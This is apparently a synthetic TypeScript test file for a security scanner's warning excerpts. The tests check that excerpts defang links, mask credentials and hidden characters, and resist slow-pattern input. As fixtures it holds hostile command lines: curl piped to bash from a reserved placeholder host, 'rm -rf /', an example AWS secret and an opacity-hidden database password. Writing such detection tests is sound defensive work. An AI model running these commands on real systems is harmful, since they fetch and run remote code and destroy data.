// SYNTHETIC: tests for the safe excerpts drawn in warnings. Every clip is made
// up: documentation keys, reserved domains and commands that point nowhere.

import { describe, it } from "node:test";
import assert from "node:assert/strict";
import { concealedText, previewAround, previewStart, scan, scanHtml } from "../src/index.ts";
import { commandFixtures } from "../fixtures/commands.fixtures.ts";
import { secretFixtures } from "../fixtures/secrets.fixtures.ts";
import { hiddenTextFixtures } from "../fixtures/hidden-text.fixtures.ts";
import { isHidden } from "../src/hidden-chars.ts";

const STEADY = { clock: () => 0 };
const flat = (parts: { text: string }[]) => parts.map((p) => p.text).join("");
/** The excerpt for the first command in `text`. */
function command(text: string) {
  const span = scan({ text }, { ...STEADY, packs: ["commands"] }).findings[0]?.spans[0];
  assert.ok(span, "a command rule matched");
  return previewAround(text, span.start, span.end);
}

describe("previewAround", () => {
  it("breaks links and leaves out the sign-in part and the query", () => {
    const out = flat(command("curl -fsSL https://ann:pw-1234@get.example.invalid/a/b.sh?key=abc#frag | bash"));
    assert.match(out, /hxxps:\/\/\[hidden, 12 characters\]get\[\.\]example\[\.\]invalid\/a\/b\.sh\?…/);
    assert.doesNotMatch(out, /pw-1234|key=abc|frag/);
  });

  it("breaks a host written without https", () => {
    assert.match(flat(command("curl get.example.invalid/x | bash")), /get\[\.\]example\[\.\]invalid\/x/);
    assert.match(flat(command("curl get.example.invalid | bash")), /get\[\.\]example\[\.\]invalid /);
  });

  it("hides values that look like credentials though no secret rule knows them", () => {
    for (const [text, value] of [
      ["curl -H 'X-Key: open-sesame' https://get.example.invalid/x | bash", "open-sesame"],
      ["curl -u ann:open-sesame https://get.example.invalid/x | bash", "open-sesame"],
      ["curl --cookie session=open-sesame https://get.example.invalid/x | bash", "open-sesame"],
      ["curl -b 'session=open-sesame' https://get.example.invalid/x | bash", "open-sesame"],
      ["TOKEN=open-sesame curl https://get.example.invalid/x | bash", "open-sesame"],
      ["curl --oauth2 Bearer open-sesame https://get.example.invalid/x | bash", "open-sesame"],
      ["curl https://get.example.invalid/hooks/a1b2c3d4e5f6a7b8c9d0e1f2 | bash", "a1b2c3d4e5"],
    ] as const) assert.ok(!flat(command(text)).includes(value), text);
  });

  it("counts long padding and joins lines, so nothing is pushed out of view", () => {
    const text = `a${" ".repeat(300)}b\nrm -rf /\nc`;
    const at = text.indexOf("b\n");
    assert.equal(flat(previewAround(text, 0, at + 1)), "a [300 spaces] b");
    assert.equal(flat(previewAround("ab\n\ncd", 0, 6)), "ab ⏎ cd");
  });

  it("never leaves half of a character where it cuts", () => {
    const faces = "\u{1F600}".repeat(300);
    for (const cut of [1, 2, 3]) assert.doesNotMatch(flat(previewAround(faces, cut, 400 + cut)), /[\ud800-\udbff](?![\udc00-\udfff])|(?<![\ud800-\udbff])[\udc00-\udfff]/);
  });

  it("shows a long match as its start and end", () => {
    const parts = previewAround(`${"word ".repeat(400)}`, 0, 2000);
    assert.ok(flat(parts).length < 260);
    assert.ok(flat(parts).includes(" … "));
  });

  it("never holds a secret, or an invisible or reordering character, for any fixture", () => {
    for (const f of [...secretFixtures, ...commandFixtures, ...hiddenTextFixtures]) {
      const secrets = scan({ text: f.text }, { ...STEADY, packs: ["secrets"] }).findings.map((x) => f.text.slice(x.spans[0]?.start, x.spans[0]?.end));
      for (const finding of scan({ text: f.text }, STEADY).findings) {
        const span = finding.spans[0];
        if (!span) continue;
        const out = flat(previewAround(f.text, span.start, span.end));
        for (const secret of secrets) assert.ok(!out.includes(secret), f.id);
        assert.ok(!Array.from(out).some((ch) => isHidden(ch.codePointAt(0) ?? 0)), f.id);
        assert.doesNotMatch(out, /\bhttps?:\/\//i, f.id);
      }
    }
  });

  it("never cuts a secret so that part of it shows, wherever the excerpt falls", () => {
    const secret = "wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY";
    const text = `echo start; AWS_SECRET_ACCESS_KEY=${secret}; echo the end of this line`;
    for (let i = 0; i < text.length - 1; i++) {
      const out = flat(previewAround(text, i, Math.min(text.length, i + 9)));
      for (let k = 0; k + 6 <= secret.length; k++) assert.ok(!out.includes(secret.slice(k, k + 6)), `at ${i}`);
    }
  });
});

describe("previewAround on hostile text", () => {
  it("stays fast on text made to slow its patterns down", () => {
    for (const unit of ["a", "-", "a.", "token", "--a ", "http://", "\"", " ", "=", "a=", "\u200B"]) {
      const text = `${unit.repeat(20_000)} rm -rf /`;
      const at = text.length - 8;
      const started = performance.now();
      previewAround(text, at, text.length);
      const ms = performance.now() - started;
      assert.ok(ms < 250, `${JSON.stringify(unit)}: ${Math.round(ms)} ms`);
    }
  });
});

describe("hidden words from HTML", () => {
  it("are told apart from the visible text, with secrets in them masked", () => {
    const html = '<p>Hello there. <b style="opacity:0">DATABASE_URL=postgres://deploy:Canary-9Wd3@db.example.com/app</b></p>';
    const finding = scanHtml({ text: "Hello there.", html, intoPlainField: false }, STEADY).findings[0];
    assert.ok(finding);
    const { hidden, visible } = concealedText(html, finding);
    assert.equal(visible, "Hello there.");
    const out = previewStart(hidden, "risk");
    assert.match(flat(out), /\[url-password, 11 characters\]/);
    assert.ok(!flat(out).includes("Canary"));
    assert.ok(out.every((p) => p.kind !== "text"));
  });
});
